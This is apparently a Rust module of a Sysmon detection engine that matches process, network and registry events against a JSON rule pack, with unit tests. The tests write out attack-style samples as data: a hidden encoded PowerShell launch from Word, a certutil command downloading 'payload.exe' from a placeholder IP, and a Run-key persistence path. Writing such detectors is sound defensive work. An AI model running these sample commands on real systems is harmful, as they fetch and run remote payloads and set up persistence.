use crate::models::{DetectionRule, RulePack};

const DEFAULT_RULES_JSON: &str = include_str!("../../../../rules/default_sysmon_rules.json");

#[derive(Debug, Clone)]
pub struct RuleMatch {
    pub rule_id: String,
    pub score: i32,
    pub reason: String,
}

pub fn load_default_rule_pack() -> RulePack {
    parse_rule_pack(DEFAULT_RULES_JSON).unwrap_or_default()
}

pub fn parse_rule_pack(json_content: &str) -> Result<RulePack, String> {
    let pack: RulePack = serde_json::from_str(json_content).map_err(|e| e.to_string())?;
    for rule in &pack.rules {
        if rule.id.trim().is_empty() || rule.title.trim().is_empty() {
            return Err("Every detection rule must define a non-empty 'id' and 'title'.".to_string());
        }
    }
    Ok(pack)
}

fn format_rule_reason(rule: &DetectionRule, detail: &str) -> String {
    match &rule.mitre_attack {
        Some(mitre) if !mitre.is_empty() => {
            format!("[{} | {}] {} ({})", rule.id, mitre, rule.title, detail)
        }
        _ => format!("[{}] {} ({})", rule.id, rule.title, detail),
    }
}

pub fn evaluate_process_create_rules(
    pack: &RulePack,
    parent_basename: Option<&str>,
    image_basename: &str,
    command_line: Option<&str>,
) -> Vec<RuleMatch> {
    let mut matches = Vec::new();
    let img_lower = image_basename.to_ascii_lowercase();
    let parent_lower = parent_basename.map(|p| p.to_ascii_lowercase());
    let cmd_lower = command_line.map(|c| c.to_ascii_lowercase());

    for rule in &pack.rules {
        if rule.event_id != 1 {
            continue;
        }

        if let Some(allowed_parents) = &rule.parent_image_any {
            let parent_ok = match &parent_lower {
                Some(p) => allowed_parents.iter().any(|ap| ap.eq_ignore_ascii_case(p)),
                None => false,
            };
            if !parent_ok {
                continue;
            }
        }

        if let Some(allowed_images) = &rule.image_any {
            if !allowed_images.iter().any(|ai| ai.eq_ignore_ascii_case(&img_lower)) {
                continue;
            }
        }

        if let Some(cmd_patterns) = &rule.command_line_contains_any {
            let cmd_ok = match &cmd_lower {
                Some(cl) => cmd_patterns
                    .iter()
                    .any(|pat| cl.contains(&pat.to_ascii_lowercase())),
                None => false,
            };
            if !cmd_ok {
                continue;
            }
        }

        let detail = match parent_basename {
            Some(p) if !p.is_empty() => format!("{} -> {}", p, image_basename),
            _ => image_basename.to_string(),
        };
        matches.push(RuleMatch {
            rule_id: rule.id.clone(),
            score: rule.severity_score,
            reason: format_rule_reason(rule, &detail),
        });
    }

    matches
}

pub fn evaluate_network_rules(
    pack: &RulePack,
    dest_ip: &str,
    dest_port: &str,
) -> Vec<RuleMatch> {
    let mut matches = Vec::new();
    for rule in &pack.rules {
        if rule.event_id != 3 {
            continue;
        }
        if let Some(ports) = &rule.destination_port_any {
            if !ports.iter().any(|p| p == dest_port) {
                continue;
            }
        } else {
            continue;
        }
        matches.push(RuleMatch {
            rule_id: rule.id.clone(),
            score: rule.severity_score,
            reason: format_rule_reason(rule, &format!("{}:{}", dest_ip, dest_port)),
        });
    }
    matches
}

pub fn evaluate_registry_rules(
    pack: &RulePack,
    event_id: i64,
    target_object: &str,
) -> Vec<RuleMatch> {
    let mut matches = Vec::new();
    let target_lower = target_object.to_ascii_lowercase();
    for rule in &pack.rules {
        if rule.event_id != event_id && !(rule.event_id == 13 && (12..=14).contains(&event_id)) {
            continue;
        }
        if let Some(patterns) = &rule.target_object_contains_any {
            if !patterns
                .iter()
                .any(|pat| target_lower.contains(&pat.to_ascii_lowercase()))
            {
                continue;
            }
        } else {
            continue;
        }
        matches.push(RuleMatch {
            rule_id: rule.id.clone(),
            score: rule.severity_score,
            reason: format_rule_reason(rule, target_object),
        });
    }
    matches
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn default_rule_pack_parses_cleanly() {
        let pack = load_default_rule_pack();
        assert!(pack.rules.len() >= 6, "Expected at least 6 built-in Sysmon rules");
    }

    #[test]
    fn detects_office_spawning_powershell() {
        let pack = load_default_rule_pack();
        let hits = evaluate_process_create_rules(
            &pack,
            Some("WINWORD.EXE"),
            "powershell.exe",
            Some("powershell.exe -NoP -W Hidden -Enc SQBFAFgA"),
        );
        let ids: Vec<&str> = hits.iter().map(|h| h.rule_id.as_str()).collect();
        assert!(ids.contains(&"TL-001"), "Should trigger TL-001 Office -> Shell");
        assert!(ids.contains(&"TL-002"), "Should trigger TL-002 Encoded/Hidden PowerShell");
    }

    #[test]
    fn benign_explorer_launching_notepad_does_not_trigger() {
        let pack = load_default_rule_pack();
        let hits = evaluate_process_create_rules(
            &pack,
            Some("explorer.exe"),
            "notepad.exe",
            Some("notepad.exe notes.txt"),
        );
        assert!(hits.is_empty());
    }

    #[test]
    fn detects_lolbin_certutil_download() {
        let pack = load_default_rule_pack();
        let hits = evaluate_process_create_rules(
            &pack,
            Some("cmd.exe"),
            "certutil.exe",
            Some("certutil.exe -urlcache -split -f http://198.51.100.12/payload.exe"),
        );
        assert!(hits.iter().any(|h| h.rule_id == "TL-003"));
    }

    #[test]
    fn detects_registry_run_key_persistence() {
        let pack = load_default_rule_pack();
        let hits = evaluate_registry_rules(
            &pack,
            13,
            "HKU\\S-1-5-21\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater",
        );
        assert!(hits.iter().any(|h| h.rule_id == "TL-005"));
    }

    #[test]
    fn detects_modbus_ot_port_502_connection() {
        let pack = load_default_rule_pack();
        let hits = evaluate_network_rules(&pack, "10.20.30.15", "502");
        assert!(hits.iter().any(|h| h.rule_id == "TL-006"));
    }
}
